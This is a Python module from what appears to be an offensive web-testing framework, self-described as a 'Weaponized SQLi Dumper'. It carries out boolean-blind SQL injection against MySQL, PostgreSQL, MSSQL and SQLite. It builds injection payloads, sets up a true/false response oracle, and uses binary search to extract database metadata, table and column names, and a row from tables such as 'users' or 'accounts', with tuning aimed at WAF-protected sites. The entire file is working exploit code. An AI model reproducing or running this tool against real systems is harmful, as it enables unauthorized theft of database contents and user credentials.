#!/usr/bin/env python3
"""TànPhá V7.1 — Weaponized SQLi Dumper (Boolean-Blind Full Enumeration).

Strategy: Boolean oracle -> binary search extraction of:
  1. db, user (fast metadata)
  2. all tables (via string_agg / group_concat)
  3. columns of target table (users if found, else first table)
  4. one row of target table (proof of data extraction)

Optimized for WAF-protected targets where UNION and error-based are blocked.
"""

import html
import re
import time
from urllib.parse import urlparse, parse_qsl, urlencode, urlunparse

from modules.base import BaseModule
from core.context import TargetContext, Evidence, Finding
from core.verification import VerificationResult, VerificationStatus


# ============================================================
# Payload Builders
# ============================================================
class PayloadBuilder:
    name = "base"
    def length_sql(self, sub): raise NotImplementedError
    def char_sql(self, sub, pos): raise NotImplementedError
    def db_sql(self): raise NotImplementedError
    def user_sql(self): raise NotImplementedError
    def tables_agg_sql(self): raise NotImplementedError
    def columns_agg_sql(self, table): raise NotImplementedError
    def cell_sql(self, table, column, row_idx): raise NotImplementedError
    def comment(self): return "-- -"


class MySQLBuilder(PayloadBuilder):
    name = "mysql"
    def length_sql(self, sub): return f"LENGTH(({sub}))"
    def char_sql(self, sub, pos): return f"ASCII(SUBSTRING(({sub}),{pos},1))"
    def db_sql(self): return "database()"
    def user_sql(self): return "user()"
    def tables_agg_sql(self): return "(SELECT group_concat(table_name SEPARATOR 0x7c7c7c) FROM information_schema.tables WHERE table_schema=database())"
    def columns_agg_sql(self, table):
        return f"(SELECT group_concat(column_name SEPARATOR 0x7c7c7c) FROM information_schema.columns WHERE table_schema=database() AND table_name=0x{table.encode().hex()})"
    def cell_sql(self, table, column, row_idx):
        return f"(SELECT `{column}` FROM `{table}` LIMIT 1 OFFSET {row_idx})"
    def comment(self): return "#"


class PostgreSQLBuilder(PayloadBuilder):
    name = "postgresql"
    def length_sql(self, sub): return f"LENGTH(CAST(({sub}) AS TEXT))"
    def char_sql(self, sub, pos): return f"ASCII(SUBSTRING(CAST(({sub}) AS TEXT),{pos},1))"
    def db_sql(self): return "current_database()"
    def user_sql(self): return "current_user"
    def tables_agg_sql(self):
        return "(SELECT string_agg(table_name::text, '|||') FROM information_schema.tables WHERE table_schema='public')"
    def columns_agg_sql(self, table):
        return f"(SELECT string_agg(column_name::text, '|||') FROM information_schema.columns WHERE table_schema='public' AND table_name='{table}')"
    def cell_sql(self, table, column, row_idx):
        return f"(SELECT CAST(\"{column}\" AS TEXT) FROM \"{table}\" LIMIT 1 OFFSET {row_idx})"
    def comment(self): return "-- -"


class MSSQLBuilder(PayloadBuilder):
    name = "mssql"
    def length_sql(self, sub): return f"LEN(CAST(({sub}) AS NVARCHAR(MAX)))"
    def char_sql(self, sub, pos): return f"ASCII(SUBSTRING(CAST(({sub}) AS NVARCHAR(MAX)),{pos},1))"
    def db_sql(self): return "DB_NAME()"
    def user_sql(self): return "SYSTEM_USER"
    def tables_agg_sql(self):
        return "(SELECT STRING_AGG(name, '|||') FROM sys.tables)"
    def columns_agg_sql(self, table):
        return f"(SELECT STRING_AGG(c.name, '|||') FROM sys.columns c JOIN sys.tables t ON c.object_id=t.object_id WHERE t.name='{table}')"
    def cell_sql(self, table, column, row_idx):
        return f"(SELECT CAST([{column}] AS NVARCHAR(MAX)) FROM [{table}] ORDER BY (SELECT NULL) OFFSET {row_idx} ROWS FETCH NEXT 1 ROWS ONLY)"
    def comment(self): return "-- -"


class SQLiteBuilder(PayloadBuilder):
    name = "sqlite"
    def length_sql(self, sub): return f"LENGTH(({sub}))"
    def char_sql(self, sub, pos): return f"UNICODE(SUBSTR(({sub}),{pos},1))"
    def db_sql(self): return "'main'"
    def user_sql(self): return "'sqlite'"
    def tables_agg_sql(self):
        return "(SELECT group_concat(name, '|||') FROM sqlite_master WHERE type='table')"
    def columns_agg_sql(self, table):
        return f"(SELECT group_concat(name, '|||') FROM pragma_table_info('{table}'))"
    def cell_sql(self, table, column, row_idx):
        return f"(SELECT \"{column}\" FROM \"{table}\" LIMIT 1 OFFSET {row_idx})"
    def comment(self): return "-- -"


BUILDERS = {
    "mysql": MySQLBuilder(),
    "postgresql": PostgreSQLBuilder(),
    "mssql": MSSQLBuilder(),
    "sqlite": SQLiteBuilder(),
}
FALLBACK_ORDER = ["postgresql", "mysql", "mssql", "sqlite"]


# ============================================================
# Core Dumper — Boolean-Blind
# ============================================================
class SQLiDumper:
    PREFIXES = ["'", "')", "-1"]

    MAX_DB_LEN = 40
    MAX_USER_LEN = 40
    MAX_TABLES_AGG_LEN = 200
    MAX_COLS_AGG_LEN = 200
    MAX_CELL_LEN = 60
    MAX_TABLES = 10
    MAX_COLUMNS = 10

    def __init__(self, http_client, auth_checker, base_url, param,
                 method="GET", timeout=20, dbms_hint=None):
        self.http = http_client
        self.auth = auth_checker
        self.base_url = base_url
        self.param = param
        self.method = method.upper()
        self.timeout = timeout
        self.dbms = dbms_hint
        self.builder = None
        self.prefix = "'"
        self.true_len = 0
        self.false_len = 0
        self.request_count = 0

    def _post_url(self):
        p = urlparse(self.base_url)
        return urlunparse((p.scheme, p.netloc, p.path, "", "", ""))

    def _get_url(self, payload):
        p = urlparse(self.base_url)
        q = dict(parse_qsl(p.query, keep_blank_values=True))
        q[self.param] = payload
        return urlunparse((p.scheme, p.netloc, p.path, p.params,
                           urlencode(q, safe=""), p.fragment))

    def _send(self, payload):
        if self.http is None:
            return None
        self.request_count += 1
        try:
            if self.method == "POST":
                res = self.http.request(
                    "POST", self._post_url(),
                    data={self.param: payload, "Submit": "Submit"},
                    headers={"Referer": self.base_url},
                    auth_checker=self.auth,
                    bypass_mutation=True, timeout=self.timeout,
                )
            else:
                res = self.http.request(
                    "GET", self._get_url(payload),
                    target_param=self.param,
                    auth_checker=self.auth,
                    bypass_mutation=True, timeout=self.timeout,
                )
            return res.response if res and res.response is not None else None
        except Exception:
            return None

    # ---------- Boolean oracle ----------
    def _capture_baseline(self, builder):
        ts, fs = [], []
        for i in range(3):
            r_t = self._send(f"{self.prefix} OR 1=1 {builder.comment()}")
            r_f = self._send(f"{self.prefix} OR 1=2 {builder.comment()}")
            if r_t is None or r_f is None:
                if i == 2:
                    return False
                continue
            if r_t.status_code >= 400 or r_f.status_code >= 400:
                if i == 2:
                    return False
                continue
            ts.append(len(r_t.text))
            fs.append(len(r_f.text))
        if not ts or not fs:
            return False
        self.true_len = sum(ts) // len(ts)
        self.false_len = sum(fs) // len(fs)
        gap = abs(self.true_len - self.false_len)
        if gap < 500:
            print(f"    [*] gap too small (T={self.true_len}, F={self.false_len})")
            return False
        for s in ts:
            if abs(s - self.true_len) > self.true_len * 0.05:
                print(f"    [*] TRUE unstable: {ts}")
                return False
        for s in fs:
            if abs(s - self.false_len) > self.false_len * 0.05:
                print(f"    [*] FALSE unstable: {fs}")
                return False
        return True

    def _is_true(self, r):
        if r is None or r.status_code >= 400:
            return None
        actual = len(r.text)
        gap = abs(self.true_len - self.false_len)
        if gap < 100:
            return None
        dt = abs(actual - self.true_len)
        df = abs(actual - self.false_len)
        if dt > gap * 0.55 and df > gap * 0.55:
            return None
        return dt < df

    def _bool_test(self, expr, builder):
        payload = f"{self.prefix} OR ({expr}) {builder.comment()}"
        for attempt in range(2):
            r = self._send(payload)
            if r is None or r.status_code >= 400:
                if attempt == 0:
                    time.sleep(0.5)
                    continue
                return None
            return self._is_true(r)
        return None

    # ---------- Binary search ----------
    def _extract_int(self, sub, builder, max_val=10000):
        low, high = 0, max_val
        while low < high:
            mid = (low + high + 1) // 2
            res = self._bool_test(f"({sub})>={mid}", builder)
            if res is True:
                low = mid
            elif res is False:
                high = mid - 1
            else:
                return None
        return low

    def _extract_char(self, sub, pos, builder):
        low, high = 32, 126
        while low < high:
            mid = (low + high) // 2
            res = self._bool_test(f"{builder.char_sql(sub, pos)}>{mid}", builder)
            if res is True:
                low = mid + 1
            elif res is False:
                high = mid
            else:
                return None
        return chr(low) if 32 <= low <= 126 else ""

    def _extract_string(self, sub, builder, max_len=100, label="", allow_partial=False):
        """Extract full string. Returns "" on failure unless allow_partial=True."""
        length = self._extract_int(builder.length_sql(sub), builder, max_len)
        if length is None or length <= 0 or length > max_len:
            print(f"    [-] {label}: length={length} (abort)")
            return ""
        print(f"    [*] {label}: len={length}")
        res = ""
        for pos in range(1, length + 1):
            # Retry once on None (ambiguity)
            c = self._extract_char(sub, pos, builder)
            if c is None:
                time.sleep(0.5)
                c = self._extract_char(sub, pos, builder)
            if c is None:
                if allow_partial:
                    print(f"    [!] {label}: partial at {pos}/{length}, got '{res}'")
                    return res
                print(f"    [!] {label}: aborted at {pos}/{length}")
                return ""
            if not c:  # non-printable
                if pos == length:
                    break
                if allow_partial:
                    return res
                return ""
            res += c
            if pos % 10 == 0 or pos == length:
                print(f"        [{pos}/{length}] {res!r}")
        return res

    # ---------- Orchestrator ----------
    def try_dialect(self, builder_name, prefix):
        builder = BUILDERS[builder_name]
        self.prefix = prefix
        print(f"[*] Try {builder_name} (prefix={prefix!r})")

        if not self._capture_baseline(builder):
            print(f"[-] {builder_name}: boolean oracle failed")
            return None

        print(f"[+] {builder_name}: CONFIRMED (T={self.true_len}, F={self.false_len})")
        self.builder = builder
        self.dbms = builder_name

        info = {}

        # 1. Metadata
        print(f"    [*] extracting db...")
        db = self._extract_string(builder.db_sql(), builder, self.MAX_DB_LEN, "db")
        if db:
            info["db"] = db
            print(f"    [+] db: {db!r}")

        print(f"    [*] extracting user...")
        user = self._extract_string(builder.user_sql(), builder, self.MAX_USER_LEN, "user")
        if user:
            info["user"] = user
            print(f"    [+] user: {user!r}")

        # 2. Tables
        print(f"    [*] enumerating tables...")
        tables_agg = self._extract_string(
            builder.tables_agg_sql(), builder, self.MAX_TABLES_AGG_LEN, "tables"
        )
        if not tables_agg:
            print(f"[-] {builder_name}: tables extraction failed (WAF or subquery blocked)")
            return self._package(builder, info, "METADATA_ONLY")

        tables = [t for t in tables_agg.split("|||") if t][: self.MAX_TABLES]
        info["tables"] = tables
        print(f"    [+] tables: {tables}")

        # 3. Columns for target table
        target = next(
            (t for t in tables if t.lower() in ("users", "user", "accounts", "members")),
            tables[0] if tables else None,
        )
        if target:
            print(f"    [*] enumerating columns for '{target}'...")
            cols_agg = self._extract_string(
                builder.columns_agg_sql(target), builder,
                self.MAX_COLS_AGG_LEN, f"{target}.columns",
            )
            if cols_agg:
                cols = [c for c in cols_agg.split("|||") if c][: self.MAX_COLUMNS]
                info[f"columns_{target}"] = cols
                print(f"    [+] {target}.columns: {cols}")

                # 4. One row of data as proof
                if cols:
                    print(f"    [*] dumping 1 row of '{{target}}'...".replace("{{target}}", target))
                    row = {}
                    for col in cols[:3]:  # limit 3 columns
                        val = self._extract_string(
                            builder.cell_sql(target, col, 0), builder,
                            self.MAX_CELL_LEN, f"{target}.{col}[0]",
                            allow_partial=True,
                        )
                        if val:
                            row[col] = val
                            print(f"    [+] {col} = {val!r}")
                    if row:
                        info[f"row_{target}_0"] = row

        return self._package(builder, info, "FULL_ENUM")

    def _package(self, builder, info, technique):
        print(f"\n[*] Total requests: {self.request_count}")
        print(f"[*] Technique: {technique}")
        summary = ", ".join(
            f"{k}={v}" for k, v in info.items() if not isinstance(v, (list, dict))
        )
        text = (f"SQLi confirmed via {self.method} param={self.param} ({technique}). "
                f"Extracted: {summary}")
        if "tables" in info:
            text += f" tables={info['tables']}"
        return {
            "dbms": builder.name,
            "method": self.method,
            "param": self.param,
            "info": info,
            "tables": info.get("tables", []),
            "target": None,
            "columns": [],
            "data": [],
            "evidence_text": text,
            "technique": technique,
        }

    def run(self):
        print("[*] Starting boolean-blind enumeration...")
        for prefix in self.PREFIXES:
            for name in FALLBACK_ORDER:
                result = self.try_dialect(name, prefix)
                if result:
                    return result
        return None


# ============================================================
# Framework Adapter
# ============================================================
class SQLiDumperModule(BaseModule):
    name = "SQLiDumper"
    module_id = "sqli_dump"
    version = "7.1 (boolean-blind full-enum)"
    vulnerability_class = "SQL_INJECTION"
    default_impact = "DATABASE_ACCESS"
    default_privilege = "LIMITED"

    COMMON_PARAMS = ["id", "user_id", "uid", "user", "cat", "category",
                     "article", "post", "page", "q"]
    NON_INJECTABLE = ("csrf", "token", "submit", "answer", "button", "s")
    MAX_TRIES = 3

    def _param_candidates(self, context):
        discovered = [
            p for p in (context.discovery.parameters or [])
            if p and p.lower() not in self.NON_INJECTABLE
        ]
        ordered = discovered[:]
        for p in self.COMMON_PARAMS:
            if p not in ordered:
                ordered.append(p)
        return ordered

    def _methods(self, context):
        first = (getattr(context.discovery, "form_method", "") or "GET").upper()
        if first not in ("GET", "POST"):
            first = "GET"
        return [first, "POST" if first == "GET" else "GET"]

    def _dumper(self, context, method, param, checker, dbms_hint=None):
        return SQLiDumper(
            http_client=context.http_client,
            auth_checker=checker,
            base_url=context.target.base_url,
            param=param,
            method=method,
            dbms_hint=dbms_hint,
        )

    def can_run(self, context: TargetContext) -> bool:
        return bool(context.target.base_url)

    def assess(self, context: TargetContext, scope_checker=None):
        print("=== TànPhá SQLi Dumper v7.1 ===")
        params = self._param_candidates(context)
        methods = self._methods(context)
        tries = 0
        for method in methods:
            for param in params:
                if tries >= self.MAX_TRIES:
                    break
                tries += 1
                d = self._dumper(context, method, param, scope_checker)
                print(f"  --> try {method} param={param!r}")
                result = d.run()
                if not result:
                    continue
                text = result["evidence_text"]
                print(f"[*] Total requests: {d.request_count}")
                return [Evidence(
                    attempt_id="sqli_dump_blind",
                    module_id=self.module_id,
                    module_version=self.version,
                    location=context.target.base_url,
                    parameter=param,
                    outcome="DUMP_SUCCESS",
                    reason_code="BLIND_SQLI_" + result["technique"],
                    reason_detail=text,
                    confidence=0.90,
                    evidence_text=text,
                    assess_payload=f"method={method};param={param};"
                                   f"dbms={result['dbms']};tech={result['technique']}",
                    baseline_reference=f"{method}:{param}:{result['dbms']}:{d.prefix}",
                )]
        print("[-] sqli_dump: all combinations failed.")
        return []

    def verify(self, context: TargetContext, evidence: Evidence,
               scope_checker=None) -> VerificationResult:
        """Quick re-confirm: just baseline (fast, ~6 requests)."""
        ref = evidence.baseline_reference or "GET:id:postgresql:'"
        parts = ref.split(":")
        method = parts[0] if len(parts) > 0 else "GET"
        param = parts[1] if len(parts) > 1 else (evidence.parameter or "id")
        dbms = parts[2] if len(parts) > 2 else "postgresql"
        prefix = parts[3] if len(parts) > 3 else "'"

        d = self._dumper(context, method, param, scope_checker, dbms_hint=dbms)
        d.prefix = prefix
        builder = BUILDERS.get(dbms)
        if builder and d._capture_baseline(builder):
            return VerificationResult(
                status=VerificationStatus.VALIDATED,
                confidence=0.90,
                reason_code="BLIND_SQLI_CONFIRMED",
                reason_detail=f"Baseline re-confirmed (T={d.true_len}, F={d.false_len})",
                verify_payload=f"method={method};param={param};dbms={dbms}",
            )
        return VerificationResult(
            status=VerificationStatus.REJECTED,
            confidence=0.0,
            reason_code="BASELINE_FAILED",
            reason_detail=f"Re-test failed via {method} param={param}.",
            verify_payload="",
        )

    def exploit(self, context: TargetContext, finding: Finding):
        return []
